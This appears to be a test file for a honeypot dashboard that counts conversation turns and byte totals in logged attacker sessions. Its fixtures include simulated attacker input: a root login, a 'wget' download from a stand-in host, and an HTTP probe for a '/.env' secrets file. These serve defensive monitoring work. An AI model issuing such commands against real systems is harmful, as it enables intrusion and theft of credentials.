import fs from "node:fs/promises"
import path from "node:path"
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest"
import { NextRequest } from "next/server"
import type { GideonEvent, IpProfile } from "@/lib/types"
import { countTurns, eventBytes, eventTurns, formatBytes, sumBytes, utf8Length } from "@/lib/turns"

// Conversation turns on the session-replay badge: each attacker input is 1 and each
// honeypot response is 1. Documentation IPs and made-up services only.

const io = (Command: string, CommandOutput = "") => ({ Command, CommandOutput })

describe("counting rule", () => {
  it("one prompt and its response make 2; two exchanges make 4", () => {
    expect(countTurns([io("uname -a", "Linux example 6.1.0")])).toBe(2)
    expect(countTurns([io("whoami", "root"), io("id", "uid=0(root)")])).toBe(4)
  })

  it("an input with an empty or missing response counts 1", () => {
    expect(eventTurns(io("exit"))).toBe(1)
    expect(eventTurns(io("exit", "   \n"))).toBe(1)
    expect(eventTurns({ Command: "ls" } as GideonEvent)).toBe(1)
    expect(countTurns([io("ls", "a b"), io("exit")])).toBe(3)
  })

  it("login, logout and blank lines add nothing", () => {
    expect(countTurns([io(""), io("  "), { Command: undefined, CommandOutput: undefined } as unknown as GideonEvent])).toBe(0)
    expect(countTurns([])).toBe(0)
  })
})

describe("byte sum", () => {
  it("counts UTF-8 bytes, including multi-byte characters and emoji", () => {
    expect(utf8Length("")).toBe(0)
    expect(utf8Length("ls -la")).toBe(6)
    expect(utf8Length("ñ")).toBe(2)
    expect(utf8Length("用户")).toBe(6)
    expect(utf8Length("😀")).toBe(4)
    for (const s of ["root ñ 用户 😀", "mixed \u0000 \u00ff \u0800 \uffff"]) expect(utf8Length(s)).toBe(Buffer.byteLength(s, "utf8"))
  })

  it("counts binary input as logged: control bytes 1 each, invalid bytes (U+FFFD) 3, lone surrogates 3", () => {
    expect(utf8Length("\u0016\u0003\u0001\u0000")).toBe(4)
    expect(utf8Length("\ufffd\ufffd")).toBe(6)
    expect(utf8Length("a\ud800b")).toBe(5) // encoded as U+FFFD
    expect(utf8Length("a\ud800b")).toBe(new TextEncoder().encode("a\ud800b").length)
  })

  it("sums input and response over a session; HTTP requests count their path", () => {
    expect(eventBytes(io("whoami", "root"))).toBe(10)
    expect(eventBytes({ ...io("", ""), Body: "a=1", Protocol: "HTTP", RequestURI: "/.env" })).toBe(8)
    expect(eventBytes({ ...io("", ""), RequestURI: "/ignored", Protocol: "SSH" })).toBe(0)
    expect(sumBytes([io("whoami", "root"), io("\u0016\u0003\ufffd", ""), io("用户", "ñ")])).toBe(10 + 5 + 8)
    expect(sumBytes([io(""), io("")])).toBe(0)
  })

  it("formats sizes for the table", () => {
    expect(formatBytes(0)).toBe("")
    expect(formatBytes(undefined)).toBe("")
    expect(formatBytes(Number.NaN)).toBe("")
    expect(formatBytes(842)).toBe("842 B")
    expect(formatBytes(1023)).toBe("1023 B")
    expect(formatBytes(12_700)).toBe("12.4 KB")
    expect(formatBytes(150 * 1024)).toBe("150 KB")
    expect(formatBytes(3.25 * 1024 * 1024)).toBe("3.3 MB")
  })
})

// ---- through the APIs ----

const A = "203.0.113.10"
const B = "198.51.100.20"
const MIN = 60_000
const at = (minutesAgo: number) => new Date(Date.now() - minutesAgo * MIN).toISOString().replace(/\.\d+Z$/, "Z")

function ev(e: Partial<GideonEvent>): GideonEvent {
  return {
    DateTime: at(30), RemoteAddr: `${e.SourceIp}:40000`, Protocol: "SSH", Command: "", CommandOutput: "", Status: "Stateless",
    Msg: "", ID: "", Environ: "", User: "", Password: "", Client: "", Headers: "", Cookies: "", UserAgent: "", HostHTTPRequest: "",
    Body: "", HTTPMethod: "", RequestURI: "", Description: "SSH decoy", SourceIp: "", SourcePort: "40000", TLSServerName: "", Handler: "",
    ...e,
  }
}

const EVENTS: GideonEvent[] = [
  // sess-1: two exchanges and an unanswered exit = 5 turns.
  ev({ DateTime: at(50), SourceIp: A, Status: "Start", ID: "sess-1", User: "root", Password: "example" }),
  ev({ DateTime: at(49), SourceIp: A, Status: "Interaction", ID: "sess-1", Command: "uname -a", CommandOutput: "Linux example" }),
  ev({ DateTime: at(48), SourceIp: A, Status: "Interaction", ID: "sess-1", Command: "wget http://files.example.net/x", CommandOutput: "saved" }),
  ev({ DateTime: at(47), SourceIp: A, Status: "Interaction", ID: "sess-1", Command: "exit" }),
  ev({ DateTime: at(46), SourceIp: A, Status: "End", ID: "sess-1" }),
  // sess-2: logged in, typed nothing = 0 turns (no badge).
  ev({ DateTime: at(20), SourceIp: B, Status: "Start", ID: "sess-2", User: "admin" }),
  ev({ DateTime: at(19), SourceIp: B, Status: "End", ID: "sess-2" }),
  // Not a session event, even with a command.
  ev({ DateTime: at(10), SourceIp: B, Command: "probe", CommandOutput: "x" }),
]

let dir: string
beforeAll(async () => {
  const base = path.join(process.cwd(), ".tmp")
  await fs.mkdir(base, { recursive: true })
  dir = await fs.mkdtemp(path.join(base, "turns-"))
})
afterAll(() => fs.rm(dir, { recursive: true, force: true }))
afterEach(() => vi.unstubAllEnvs())

async function setup() {
  const d = await fs.mkdtemp(path.join(dir, "case-"))
  const log = path.join(d, "gideon.log")
  await fs.writeFile(log, [...EVENTS].reverse().map((e) => JSON.stringify({ level: "info", msg: "New Event", event: e })).join("\n") + "\n")
  const env = { GIDEON_LOG_FILE: log, GIDEON_DEMO: "false", GIDEON_SERVICES_DIR: path.join(d, "services"), DASHBOARD_DATA_DIR: d, GIDEON_ENV_FILE: path.join(d, ".env") }
  vi.resetModules()
  for (const [k, v] of Object.entries(env)) vi.stubEnv(k, v)
  return { events: await import("@/app/api/events/route"), ip: await import("@/app/api/insights/ip/route") }
}

const get = (p: string) => new NextRequest(`http://localhost${p}`)

describe("turns in the APIs", () => {
  it("adds session stats only when asked (withStats=1), so pollers don't pay for them", async () => {
    const { events } = await setup()
    for (const p of ["", "&withStats=0", "&withStats=true"]) {
      const body = (await (await events.GET(get(`/api/events?range=all${p}`))).json()) as Record<string, unknown>
      expect(body.items).toHaveLength(EVENTS.length)
      expect(body).not.toHaveProperty("turns")
      expect(body).not.toHaveProperty("bytes")
    }
  })

  it("each events page carries the turns of its sessions, counted over the whole session", async () => {
    const { events } = await setup()
    const body = (await (await events.GET(get("/api/events?range=all&withStats=1"))).json()) as { turns: Record<string, number> }
    expect(body.turns).toEqual({ "sess-1": 5 })
    // Under a search the page shows fewer events, but the badge still counts the whole session.
    const searched = (await (await events.GET(get("/api/events?range=all&q=wget&withStats=1"))).json()) as { items: GideonEvent[]; turns: Record<string, number> }
    expect(searched.items).toHaveLength(1)
    expect(searched.turns).toEqual({ "sess-1": 5 })
  })

  it("each row carries bytes: its whole session's, or its own outside a session", async () => {
    const { events } = await setup()
    const body = (await (await events.GET(get("/api/events?range=all&withStats=1"))).json()) as { items: GideonEvent[]; bytes: (number | null)[] }
    const sess1 = utf8Length("uname -aLinux example") + utf8Length("wget http://files.example.net/xsaved") + utf8Length("exit")
    const byRow = body.items.map((e, i) => [e.ID || e.Command, body.bytes[i]])
    expect(byRow).toEqual([
      ["probe", 6], // not a session event: just its own command + output
      ["sess-2", 0], // a session with nothing said
      ["sess-2", 0],
      ["sess-1", sess1],
      ["sess-1", sess1],
      ["sess-1", sess1],
      ["sess-1", sess1],
      ["sess-1", sess1],
    ])
  })

  it("the IP drawer's sessions carry turns; none when the session had no conversation", async () => {
    const { ip } = await setup()
    const a = (await (await ip.GET(get(`/api/insights/ip?ip=${A}`))).json()) as IpProfile
    expect(a.sessions.map((s) => [s.id, s.turns])).toEqual([["sess-1", 5]])
    const b = (await (await ip.GET(get(`/api/insights/ip?ip=${B}`))).json()) as IpProfile
    expect(b.sessions).toHaveLength(1)
    expect(b.sessions[0].turns).toBeUndefined()
  })
})
